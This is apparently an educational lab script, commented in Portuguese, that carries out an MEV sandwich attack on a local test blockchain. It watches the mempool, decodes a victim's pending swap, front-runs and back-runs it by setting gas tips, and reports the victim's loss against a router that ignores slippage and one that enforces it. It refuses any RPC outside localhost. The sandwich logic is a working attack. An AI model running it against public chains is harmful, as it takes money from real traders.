// Sanduiche (MEV) de verdade, no mempool publico da rede multi-node.
//
// 1) "searcher" (conta #1 do laboratorio) observa as txs PENDENTES; ao ver uma troca de outra
//    conta num dos roteadores do MiniSwap, envia um front-run com gorjeta MAIOR e um
//    back-run com gorjeta MENOR (assim o produtor do bloco as ordena: front, vitima, back).
// 2) a vitima (conta #3) envia uma troca confiando em 2% de slippage.
// 3) o relatorio mostra em que bloco/posicao cada tx entrou e quanto cada lado ganhou/perdeu.
//
// Contra o roteador VULNERAVEL (ignora o limite de slippage) o ataque da lucro; contra o
// CORRIGIDO a troca da vitima reverte e o searcher perde as taxas. Na vida real nada garante
// que as 3 txs caiam no mesmo bloco: o relatorio diz quando o sanduiche saiu "dividido".
//
// So para a chain LOCAL do laboratorio (chaves da mnemonica publica do Foundry).
// Variaveis: RPC_URL, CHAIN_ID, ROUTER=vuln|fixed (padrao vuln), VICTIM_AMOUNT (10000),
// EVE_MULT (4: capital do atacante = 4x a troca da vitima).
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import {
  createPublicClient, createWalletClient, decodeFunctionData, defineChain, formatUnits, http, maxUint256, parseAbi, parseUnits,
} from 'viem';
import { mnemonicToAccount } from 'viem/accounts';

const env = process.env;
// RPC_URL e CHAIN_ID vem do chain.env (./lab/chain-up.sh); sem padrao de dev node.
if (!env.RPC_URL || !env.CHAIN_ID) { console.error('[erro] defina RPC_URL e CHAIN_ID (use os scripts ./lab/*.sh, que leem o chain.env).'); process.exit(1); }
// Guarda de escopo (copia de shop/app/guard.js): so opera em RPC local 127.0.0.1/localhost.
function localUrl(value, what) {
  let u; try { u = new URL(value); } catch { u = null; }
  if (!u || !['http:', 'https:'].includes(u.protocol) || !['127.0.0.1', 'localhost'].includes(u.hostname)) {
    console.error(`[erro] ${what} '${value}' recusada: este laboratorio so opera em 127.0.0.1/localhost.`); process.exit(1);
  }
  return u.href.replace(/\/$/, '');
}
const RPC_URL = localUrl(env.RPC_URL, 'RPC_URL');
const CHAIN_ID = Number(env.CHAIN_ID);
const USE_FIXED = (env.ROUTER ?? 'vuln') === 'fixed';
const VICTIM_AMOUNT = parseUnits(env.VICTIM_AMOUNT ?? '10000', 18);
const EVE_MULT = BigInt(env.EVE_MULT ?? 4);
const MNEMONIC = 'test test test test test test test test test test test junk'; // PUBLICA (Foundry)
const GWEI = 10n ** 9n;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const fmt = (v) => Number(formatUnits(v, 18)).toFixed(2);

const erc20 = parseAbi([
  'function balanceOf(address) view returns (uint256)', 'function approve(address,uint256) returns (bool)',
  'function mint(address,uint256)',
]);
const routerAbi = parseAbi([
  'function quote(address,address,uint256) view returns (uint256)',
  'function swapExactTokensForTokens(uint256,uint256,address,address,address,uint256) returns (uint256)',
]);

// ---------------------------------------------------------------- enderecos (broadcast do forge script)
const root = join(import.meta.dirname, '..');
const created = (script) => {
  const file = join(root, 'broadcast', script, String(CHAIN_ID), 'run-latest.json');
  try { return JSON.parse(readFileSync(file, 'utf8')).transactions.filter((t) => t.transactionType === 'CREATE'); }
  catch { throw new Error(`nao achei ${file}. Rode o deploy antes (./lab/lab.sh) e confira CHAIN_ID=${CHAIN_ID}.`); }
};
const nth = (list, name, i = 0) => {
  const a = list.filter((t) => t.contractName === name)[i]?.contractAddress;
  if (!a) throw new Error(`contrato ${name}#${i} nao encontrado no broadcast`);
  return a;
};
const dep = created('Deploy.s.sol'); const prot = created('DeployProtocol.s.sol');
const tokenA = nth(dep, 'MockERC20', 0); const tokenB = nth(dep, 'MockERC20', 1);
const routerVuln = nth(prot, 'MiniSwapRouterVulnerable'); const routerFixed = nth(prot, 'MiniSwapRouter');
const victimRouter = USE_FIXED ? routerFixed : routerVuln;

// ---------------------------------------------------------------- clientes
const chain = defineChain({
  id: CHAIN_ID, name: 'lab', nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 },
  rpcUrls: { default: { http: [RPC_URL] } },
});
const pub = createPublicClient({ chain, transport: http(RPC_URL) });
const mk = (i) => { const account = mnemonicToAccount(MNEMONIC, { addressIndex: i }); return { account, address: account.address, wallet: createWalletClient({ account, chain, transport: http(RPC_URL) }) }; };
const eve = mk(1); const victim = mk(3);
const read = (address, abi, functionName, args = []) => pub.readContract({ address, abi, functionName, args });
const bal = (token, who) => read(token, erc20, 'balanceOf', [who]);
const done = async (hash) => pub.waitForTransactionReceipt({ hash });
const tx = (who, address, abi, functionName, args, extra = {}) => who.wallet.writeContract({ address, abi, functionName, args, ...extra });

if ((await pub.getCode({ address: routerVuln }) ?? '0x') === '0x') throw new Error('contratos nao encontrados na chain (deploy antigo?).');
const eveCap = VICTIM_AMOUNT * EVE_MULT;
console.log(`Roteador da vitima: ${USE_FIXED ? 'CORRIGIDO (respeita slippage)' : 'VULNERAVEL (ignora slippage)'} | troca da vitima: ${fmt(VICTIM_AMOUNT)} WETH | capital do atacante: ${fmt(eveCap)} WETH`);

// ---------------------------------------------------------------- preparacao (saldos e aprovacoes)
console.log('==> Preparando contas (mint de WETH e aprovacoes)...');
await Promise.all([
  (async () => {
    await done(await tx(eve, tokenA, erc20, 'mint', [eve.address, eveCap]));
    await done(await tx(eve, tokenA, erc20, 'approve', [routerVuln, maxUint256]));
    await done(await tx(eve, tokenB, erc20, 'approve', [routerVuln, maxUint256]));
  })(),
  (async () => {
    await done(await tx(victim, tokenA, erc20, 'mint', [victim.address, VICTIM_AMOUNT]));
    await done(await tx(victim, tokenA, erc20, 'approve', [victimRouter, maxUint256]));
  })(),
]);

// ---------------------------------------------------------------- searcher: observa o mempool
const mine = { front: null, back: null, in: 0n, out: 0n };
let armed = false;
async function onPending(hash) {
  if (armed) return;
  const t = await pub.getTransaction({ hash }).catch(() => null);
  if (!t?.to || t.from === eve.address || ![routerVuln, routerFixed].some((r) => r.toLowerCase() === t.to.toLowerCase())) return;
  let d; try { d = decodeFunctionData({ abi: routerAbi, data: t.input }); } catch { return; }
  if (d.functionName !== 'swapExactTokensForTokens' || d.args[2].toLowerCase() !== tokenA.toLowerCase()) return;
  armed = true;
  const [amountIn] = d.args;
  const base = (await pub.getBlock()).baseFeePerGas ?? GWEI;
  const vTip = t.maxPriorityFeePerGas ?? GWEI;
  const frontTip = vTip * 3n + GWEI; const backTip = vTip / 2n > 0n ? vTip / 2n : 1n;
  mine.in = amountIn * EVE_MULT < eveCap ? amountIn * EVE_MULT : eveCap;
  mine.out = await read(routerVuln, routerAbi, 'quote', [tokenA, tokenB, mine.in]); // o que o front-run vai render
  console.log(`[searcher] viu troca pendente ${hash.slice(0, 12)}... de ${t.from.slice(0, 8)}: ${fmt(amountIn)} WETH -> envio front-run (gorjeta ${frontTip / GWEI} gwei) e back-run (${Number(backTip) / 1e9} gwei)`);
  const nonce = await pub.getTransactionCount({ address: eve.address, blockTag: 'pending' });
  const fees = (tip) => ({ gas: 300_000n, maxPriorityFeePerGas: tip, maxFeePerGas: base * 2n + tip });
  const deadline = BigInt(Math.floor(Date.now() / 1000) + 600);
  // gas e nonce explicitos: o back-run nao poderia ser estimado antes de o front-run existir
  mine.front = await tx(eve, routerVuln, routerAbi, 'swapExactTokensForTokens', [mine.in, 0n, tokenA, tokenB, eve.address, deadline], { nonce, ...fees(frontTip) });
  mine.back = await tx(eve, routerVuln, routerAbi, 'swapExactTokensForTokens', [mine.out, 0n, tokenB, tokenA, eve.address, deadline], { nonce: nonce + 1, ...fees(backTip) });
}
const unwatch = pub.watchPendingTransactions({ onTransactions: (hs) => hs.forEach((h) => onPending(h).catch((e) => console.log('[searcher] erro:', e.shortMessage ?? e.message))), poll: true, pollingInterval: 100 });
await sleep(1500); // deixa o filtro de pendentes ativo antes da vitima enviar

// ---------------------------------------------------------------- vitima troca
const eveA0 = await bal(tokenA, eve.address); const vicB0 = await bal(tokenB, victim.address);
const quoted = await read(routerFixed, routerAbi, 'quote', [tokenA, tokenB, VICTIM_AMOUNT]);
const minOut = (quoted * 98n) / 100n;
const base = (await pub.getBlock()).baseFeePerGas ?? GWEI; const vTip = 2n * GWEI;
console.log(`==> Vitima troca ${fmt(VICTIM_AMOUNT)} WETH esperando ~${fmt(quoted)} XMR (minimo ${fmt(minOut)})...`);
const vHash = await tx(victim, victimRouter, routerAbi, 'swapExactTokensForTokens',
  [VICTIM_AMOUNT, minOut, tokenA, tokenB, victim.address, BigInt(Math.floor(Date.now() / 1000) + 600)],
  { gas: 300_000n, maxPriorityFeePerGas: vTip, maxFeePerGas: base * 2n + vTip });
const vRcpt = await done(vHash);
for (let i = 0; i < 40 && !mine.back; i++) await sleep(500);
const fRcpt = mine.front ? await done(mine.front) : null;
const bRcpt = mine.back ? await done(mine.back) : null;
unwatch();

// ---------------------------------------------------------------- relatorio
const pos = (r) => (r ? `bloco ${r.blockNumber} posicao ${r.transactionIndex} (${r.status})` : 'nao enviada');
const vicGot = (await bal(tokenB, victim.address)) - vicB0;
const eveProfit = (await bal(tokenA, eve.address)) - eveA0;
console.log('\n================ RELATORIO DO SANDUICHE ================');
console.log(`front-run : ${pos(fRcpt)}`);
console.log(`vitima    : ${pos(vRcpt)}`);
console.log(`back-run  : ${pos(bRcpt)}`);
const same = fRcpt && bRcpt && fRcpt.blockNumber === vRcpt.blockNumber && bRcpt.blockNumber === vRcpt.blockNumber
  && fRcpt.transactionIndex < vRcpt.transactionIndex && vRcpt.transactionIndex < bRcpt.transactionIndex;
console.log(`ordem     : ${same ? 'sanduiche COMPLETO no mesmo bloco (front, vitima, back)' : 'dividido/fora de ordem (as 3 txs nao cairam juntas no mesmo bloco)'}`);
if (vRcpt.status === 'success') {
  const loss = quoted > 0n ? Number((quoted - vicGot) * 10000n / quoted) / 100 : 0;
  console.log(`vitima recebeu ${fmt(vicGot)} XMR (cotacao era ${fmt(quoted)}): perdeu ${loss}% para o sanduiche`);
} else {
  console.log('vitima: a troca REVERTEU (limite de slippage respeitado): nenhum XMR perdido, so o gas.');
}
console.log(`atacante  : ${eveProfit >= 0n ? 'LUCRO' : 'PREJUIZO'} de ${fmt(eveProfit < 0n ? -eveProfit : eveProfit)} WETH`);
console.log('========================================================');
process.exit(0);
